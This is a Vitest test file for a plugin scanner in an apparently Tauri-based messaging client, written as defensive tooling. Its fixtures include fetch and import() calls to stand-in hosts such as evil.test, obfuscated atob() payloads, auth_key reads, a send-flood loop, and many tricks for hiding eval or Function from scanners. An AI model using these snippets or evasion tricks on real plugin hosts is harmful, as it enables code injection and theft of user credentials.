import { describe, expect, it } from "vitest";
import { computePluginSha256, parsePluginManifest, scanPluginSource } from "../scanner";

describe("plugin manifest parser & static security scanner", () => {
  it("parses JSDoc manifest tags and infers hooks as capabilities", () => {
    const src = `
      // @id calc-pro
      // @name Калькулятор Pro
      // @version 2.1.0
      // @author Alice
      // @description Вычисляет выражения
      return {
        onSendMessage(ctx) {
          return { action: "modify", text: ctx.text };
        },
      };
    `;
    const manifest = parsePluginManifest(src);
    expect(manifest.id).toBe("calc-pro");
    expect(manifest.name).toBe("Калькулятор Pro");
    expect(manifest.version).toBe("2.1.0");
    expect(manifest.author).toBe("Alice");
    expect(manifest.permissions).toContain("messages.send");
  });

  it("parses exteraGram-style __id__/__permissions__ metadata", () => {
    const src = `
      const __id__ = "extera-style";
      const __name__ = "Extera Style";
      const __version__ = "1.2.0";
      const __author__ = "Bob";
      const __permissions__ = ["ui", "menus"];
      sdk.registerMenu({ id: "hello", location: "message", label: "Привет" });
      return {};
    `;
    const report = scanPluginSource(src);
    expect(report.valid).toBe(true);
    expect(report.manifest.id).toBe("extera-style");
    expect(report.manifest.permissions).toContain("menus");
    expect(report.risk).toBe("low");
  });

  it("blocks dynamic code while retaining high-risk findings for fetch and __TAURI__", () => {
    const dangerous = `
      // @id bad-plugin
      fetch("https://evil.example");
      eval("1+1");
      window.__TAURI__?.invoke("x");
      return {};
    `;
    const report = scanPluginSource(dangerous);
    expect(report.valid).toBe(false);
    expect(report.risk).toBe("high");
    expect(report.findings.some((f) => f.pattern === "fetch()")).toBe(true);
    expect(report.findings.some((f) => f.pattern === "eval()")).toBe(true);
    expect(report.findings.some((f) => f.pattern === "__TAURI__")).toBe(true);

    const invalidId = scanPluginSource("// @id ../escape\nreturn {};");
    expect(invalidId.valid).toBe(false);
    expect(invalidId.validationError).toBeTruthy();
  });

  it("enforces protection levels (maximum/standard/optimal), obfuscation, sensitive APIs & SHA-256 blocklist", async () => {
    const obf = `
      // @id obf-plugin
      const payload = atob("aGVsbG8=");
      const fn = window[payload];
      const dump = auth_key + stars_balance;
      while (true) { sendMessage("spam"); }
      return {};
    `;
    const maxReport = scanPluginSource(obf, { level: "maximum" });
    expect(maxReport.valid).toBe(false);
    expect(maxReport.risk).toBe("high");
    expect(maxReport.findings.some((f) => f.pattern === "Obfuscated atob()")).toBe(true);
    expect(maxReport.findings.some((f) => f.pattern === "Sensitive Telegram API")).toBe(true);
    expect(maxReport.findings.some((f) => f.pattern === "Send flood loop")).toBe(true);

    const optReport = scanPluginSource(obf, { level: "optimal" });
    expect(optReport.valid).toBe(true);

    const clean = `// @id clean-demo\nreturn { onLinkClick() { return { action: "allow" }; } };`;
    const sha = await computePluginSha256(clean);
    expect(sha).toMatch(/^[0-9a-f]{16,64}$/);
    const blocked = scanPluginSource(clean, { sha256: sha, blockedHashes: [sha] });
    expect(blocked.valid).toBe(false);
    expect(blocked.findings.some((f) => f.pattern === "SHA-256 blocklist")).toBe(true);
  });

  it("detects high-entropy payloads in standard/maximum levels and skips in optimal", () => {
    const highEntropy = `
      // @id entropy-test
      const blob = "a9Z3kQ8mW2pX7vB1nC4rT6yU0jH5gF9dS2lK8qP3wE7zM1xN4cV6bA0oI5uY9tR2eW8qA3sD7fG1hJ4kL6zX0cV5bN9mQ2";
      return {};
    `;
    const std = scanPluginSource(highEntropy, { level: "standard" });
    expect(std.findings.some((f) => f.pattern === "High-entropy payload")).toBe(true);
    const opt = scanPluginSource(highEntropy, { level: "optimal" });
    expect(opt.findings.some((f) => f.pattern === "High-entropy payload")).toBe(false);
  });

  it("flags dynamic import() as high risk and fails closed when blockedHashes lacks valid sha256", () => {
    const dynImport = `// @id dyn-import\nconst m = import("https://evil.test/x.js");\nreturn {};`;
    const rep = scanPluginSource(dynImport, { level: "standard" });
    expect(rep.risk).toBe("high");
    expect(rep.findings.some((f) => f.severity === "high")).toBe(true);
    expect(rep.valid).toBe(false);
    expect(scanPluginSource(dynImport, { level: "optimal" }).valid).toBe(false);
    expect(scanPluginSource(dynImport, { level: "maximum" }).valid).toBe(false);

    const clean = `// @id clean-block\nreturn {};`;
    const missingSha = scanPluginSource(clean, { blockedHashes: ["a".repeat(64)] });
    expect(missingSha.valid).toBe(false);
  });

  it("continues scanning after Unicode line separators end line comments", () => {
    for (const lineSeparator of [String.fromCharCode(0x2028), String.fromCharCode(0x2029)]) {
      const source = `// @id unicode-import-test\n// harmless${lineSeparator}import("data:text/javascript,export default 1");\nreturn {};`;
      expect(() => new Function(source), `valid JavaScript with ${lineSeparator}`).not.toThrow();

      const report = scanPluginSource(source);
      expect(report.valid, `scanner should block import() after ${lineSeparator}`).toBe(false);
      expect(report.findings.some((finding) => finding.pattern === "import()"), `${lineSeparator} import finding`).toBe(true);
    }
  });

  it("catches comment-split eval/import, indirect eval, Reflect.construct(Function), and preserves asterisks in metadata", () => {
    const sneaky = `
      /* @id sneaky-plug
         @name Math 2*2 Helper
      */
      const a = import/*x*/("https://evil.test/a.js");
      const b = eval/*x*/("1+1");
      const c = (0, eval)("2+2");
      const d = Reflect.construct(Function, ["return 1"]);
      return {};
    `;
    const rep = scanPluginSource(sneaky, { level: "maximum" });
    expect(rep.manifest.name).toBe("Math 2*2 Helper");
    expect(rep.valid).toBe(false);
    expect(rep.risk).toBe("high");
    expect(rep.findings.filter((f) => f.severity === "high").length).toBeGreaterThanOrEqual(3);

    // Regex literals containing /* or // must never hide subsequent risky calls.
    const regexBypass1 = `// @id re-bypass-1\nconst re = /[/*]/;\neval("fetch('https://evil.test/x.js')");\nreturn {};`;
    const r1 = scanPluginSource(regexBypass1, { level: "maximum" });
    expect(r1.valid).toBe(false);
    expect(r1.risk).toBe("high");

    const regexBypass2 = `// @id re-bypass-2\nconst re = /x\\/\\//; eval("globalThis.__TAURI__");\nreturn {};`;
    const r2 = scanPluginSource(regexBypass2, { level: "maximum" });
    expect(r2.valid).toBe(false);
    expect(r2.risk).toBe("high");
  });

  it("rejects direct and reflective aliases for dynamic code at every protection level", () => {
    for (const source of [
      `// @id direct-alias\nconst F = Function; F("return 1"); return {};`,
      `// @id global-function-property\nconst F = globalThis.Function; F("return 1"); return {};`,
      `// @id self-function-property\nconst F = self.Function; F("return 1"); return {};`,
      `// @id optional-global-function-property\nglobalThis?.Function("return 1"); return {};`,
      `// @id optional-computed-global-function\nconst F = self?.["Function"]; F("return 1"); return {};`,
      `// @id optional-joined-global-function\nconst F = self?.["Fun" + "ction"]; F("return 1"); return {};`,
      `// @id global-eval-property\nglobalThis.eval("1+1"); return {};`,
      `// @id bracket-alias\nconst F = globalThis["Function"]; F("return 1"); return {};`,
      `// @id reflect-alias\nconst e = Reflect.get(globalThis, "eval"); e("1+1"); return {};`,
      `// @id computed-constructor\n[]["filter"]["constructor"]("return 1")(); return {};`,
      `// @id reflect-constructor\nconst C = Reflect.get([], "constructor"); C("return 1")(); return {};`,
      `// @id optional-eval\neval?.("1+1"); return {};`,
      `// @id template-import\nconst x = \`prefix \${import/*x*/("data:text/javascript,export default 1")}\`; return {};`,
    ]) {
      for (const level of ["optimal", "standard", "maximum"] as const) {
        const report = scanPluginSource(source, { level });
        expect(report.valid, `${level}: ${source}`).toBe(false);
        expect(report.risk).toBe("high");
      }
    }
  });

  it("does not block documentation strings or comments that mention dynamic code", () => {
    for (const source of [
      `// @id prose-import\nconst note = "Plugins may use import('x') in examples"; return {};`,
      `// @id template-prose\nconst note = \`Use import("x") to load a module\`; return {};`,
      `// @id comment-prose\n// Example: import("x") is forbidden\nreturn {};`,
      `// @id prose-function\nconst note = "Function('x') is blocked"; return {};`,
      `// @id prose-constructor\nconst note = "The constructor property is restricted"; return {};`,
      `// @id prose-ignored-function\nconst label = "Function"; return {};`,
      `// @id prose-tauri\nconst note = "window.__TAURI__.invoke('x')"; return {};`,
    ]) {
      expect(scanPluginSource(source).valid, source).toBe(true);
    }
  });

  it("still blocks computed constructor and dynamic-global access after masking prose", () => {
    for (const source of [
      `// @id computed-constructor-doc\nconst note = "constructor is blocked in examples"; ({} )["constructor"]("return 1"); return {};`,
      `// @id computed-function\nconst F = globalThis["Function"]; F("return 1"); return {};`,
      `// @id computed-joined-function\nconst F = globalThis["Fun" + "ction"]; F("return 1"); return {};`,
      `// @id reflected-eval\nconst e = Reflect.get(globalThis, "eval"); e("1+1"); return {};`,
    ]) {
      expect(scanPluginSource(source).valid, source).toBe(false);
    }
  });

  it("keeps scanning after regex literals, including regexes inside template expressions", () => {
    const topLevelRegex = `// @id regex-before-import
const expression = /'/;
import("data:text/javascript,export default 1");
return {};`;
    const templateRegex = `// @id regex-template-import
const value = \`\${/}/.test("x"), import("data:text/javascript,export default 1")}\`;
return {};`;
    const templateDivisionRegex = `// @id regex-template-division-import
const value = \`\${1 / /}/.test("x"), import("data:text/javascript,export default 1")}\`;
return {};`;
    const harmlessRegex = `// @id harmless-regex
const expression = /import\\("x"\\)/;
return {};`;

    expect(scanPluginSource(topLevelRegex).valid).toBe(false);
    expect(scanPluginSource(topLevelRegex).findings.some((finding) => finding.pattern === "import()")).toBe(true);
    expect(scanPluginSource(templateRegex).valid).toBe(false);
    expect(scanPluginSource(templateRegex).findings.some((finding) => finding.pattern === "import()")).toBe(true);
    expect(scanPluginSource(templateDivisionRegex).valid).toBe(false);
    expect(scanPluginSource(templateDivisionRegex).findings.some((finding) => finding.pattern === "import()")).toBe(true);
    expect(scanPluginSource(harmlessRegex).valid).toBe(true);
  });

  it("enforces the 256 KiB source limit in UTF-8 bytes even when UTF-16 length is below 256k", () => {
    // 140,000 Cyrillic chars = 140,000 UTF-16 code units (< 262,144), but 280,000 UTF-8 bytes (> 262,144).
    const multibyte = `// @id utf8-heavy\nconst s = "${"Я".repeat(140_000)}";\nreturn {};`;
    expect(multibyte.length).toBeLessThan(256 * 1024);
    expect(new TextEncoder().encode(multibyte).byteLength).toBeGreaterThan(256 * 1024);

    const rep = scanPluginSource(multibyte);
    expect(rep.valid).toBe(false);
    expect(rep.risk).toBe("high");
  });
});
